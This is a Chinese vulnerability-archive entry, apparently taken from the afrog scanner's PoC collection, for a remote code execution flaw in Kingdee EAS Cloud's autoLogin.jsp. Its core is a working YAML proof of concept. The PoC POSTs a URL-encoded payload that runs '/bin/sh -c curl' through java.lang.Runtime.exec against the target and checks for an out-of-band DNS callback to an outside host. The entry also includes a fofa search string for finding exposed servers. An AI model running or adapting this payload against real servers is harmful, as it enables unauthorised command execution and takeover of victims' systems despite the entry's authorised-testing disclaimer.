---
title: 'jindie-eas-autologin-rce: 金蝶 EAS Cloud autoLogin.jsp 远程代码执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: 金蝶
product: 金蝶EAS Cloud
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jindie-eas-autologin-rce.yaml
biupoc_url: https://poc.biu.life/ti/aKDbaXqoT1s3A3mGdtx-g-7QDmQrDXuVi8E7Esfo5CQMzLB7UkxNR5IsJjSNxIYQczk01woGAfpu3AnmIBzmD39rFNlp2MRTOKgYgwke8HksY4PzAr6i02WCQYvGjVP5bIAkYooa3g
references:
- https://cn-sec.com/archives/tag/%E9%87%91%E8%9D%B6eas
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.tutusec.com/page/4?orderby=comment_count
- https://vip.bdziyi.com/1788/
- https://www.zhihu.com/question/652641802/answer/1927524838223901200
- https://deded.de/upload/hw%E6%BC%8F%E6%B4%9E%EF%BC%88%E7%9C%9F%EF%BC%89by%20AdySec_%E5%89%AF%E6%9C%AC%20(1).xlsx
- https://stack.chaitin.com/vuldb/detail/b9f49bb0-9b2f-40eb-921e-2f822b1bc8cd
- https://blog.csdn.net/hackzkaq/article/details/133812942
- https://zhuanlan.zhihu.com/p/661093930
---

# jindie-eas-autologin-rce: 金蝶 EAS Cloud autoLogin.jsp 远程代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aKDbaXqoT1s3A3mGdtx-g-7QDmQrDXuVi8E7Esfo5CQMzLB7UkxNR5IsJjSNxIYQczk01woGAfpu3AnmIBzmD39rFNlp2MRTOKgYgwke8HksY4PzAr6i02WCQYvGjVP5bIAkYooa3g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：金蝶EAS Cloud
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

金蝶 EAS Cloud 是金蝶软件公司推出的一套企业级应用软件套件，旨在帮助企业实现全面的管理和业务流程优化。金蝶 EAS Cloud 的autoLogin.jsp 路径存在远程代码执行漏洞，攻击者可以利用这个漏洞注入恶意代码，从而控制服务器，进行包括数据窃取、网站篡改、服务器资源滥用等在内的多种恶意行为。fofa: app="Kingdee-EAS"

## PoC

```yaml
id: jindie-eas-autologin-rce

info:
  name: 金蝶 EAS Cloud autoLogin.jsp 远程代码执行漏洞
  author: avic123
  severity: critical
  verified: true
  description: |-
    金蝶 EAS Cloud 是金蝶软件公司推出的一套企业级应用软件套件，旨在帮助企业实现全面的管理和业务流程优化。金蝶 EAS Cloud 的autoLogin.jsp 路径存在远程代码执行漏洞，攻击者可以利用这个漏洞注入恶意代码，从而控制服务器，进行包括数据窃取、网站篡改、服务器资源滥用等在内的多种恶意行为。
    fofa: app="Kingdee-EAS"
  reference:
    - https://vip.bdziyi.com/58091/
  tags: jindie,EAS,rce
  created: 2025/8/19

set:
  oob: oob()
  oobHTTP: oob.HTTP
  oobDNS: oob.DNS
  hostname: request.url.host
rules:
  r0:
    request:
      method: POST
      path: /easportal/autoLogin.jsp
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: |
        defaultPage=/autoLogin.jsp%3fdefaultPage%3d/BIReport%26json%3d1%2529%253Bvar%2520cc%253Dnew%2520Array%2528%2527%252Fbin%252Fsh%2527%252C%2520%2527-c%2527%252C%2520%2527curl%2520http%253A%252F%252F{{{{oobDNS}}}}%252FQ12345%2527%2529%253Bjava.lang.Runtime.getRuntime%2528%2529.exec%2528cc%2529%253B%252F%
    expression: response.status == 200 && oobCheck(oob, oob.ProtocolDNS, 3)

expression: r0()
```

独立文件：[`pocs/2025/2025_jindie-eas-autologin-rce-金蝶-eas-cloud-autologin-jsp-远程代码执行漏洞.yaml`](../../pocs/2025/2025_jindie-eas-autologin-rce-金蝶-eas-cloud-autologin-jsp-远程代码执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jindie-eas-autologin-rce.yaml
- https://cn-sec.com/archives/tag/%E9%87%91%E8%9D%B6eas
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.tutusec.com/page/4?orderby=comment_count
- https://vip.bdziyi.com/1788/
- https://www.zhihu.com/question/652641802/answer/1927524838223901200
- https://deded.de/upload/hw%E6%BC%8F%E6%B4%9E%EF%BC%88%E7%9C%9F%EF%BC%89by%20AdySec_%E5%89%AF%E6%9C%AC%20(1).xlsx
- https://stack.chaitin.com/vuldb/detail/b9f49bb0-9b2f-40eb-921e-2f822b1bc8cd
- https://blog.csdn.net/hackzkaq/article/details/133812942
- https://zhuanlan.zhihu.com/p/661093930
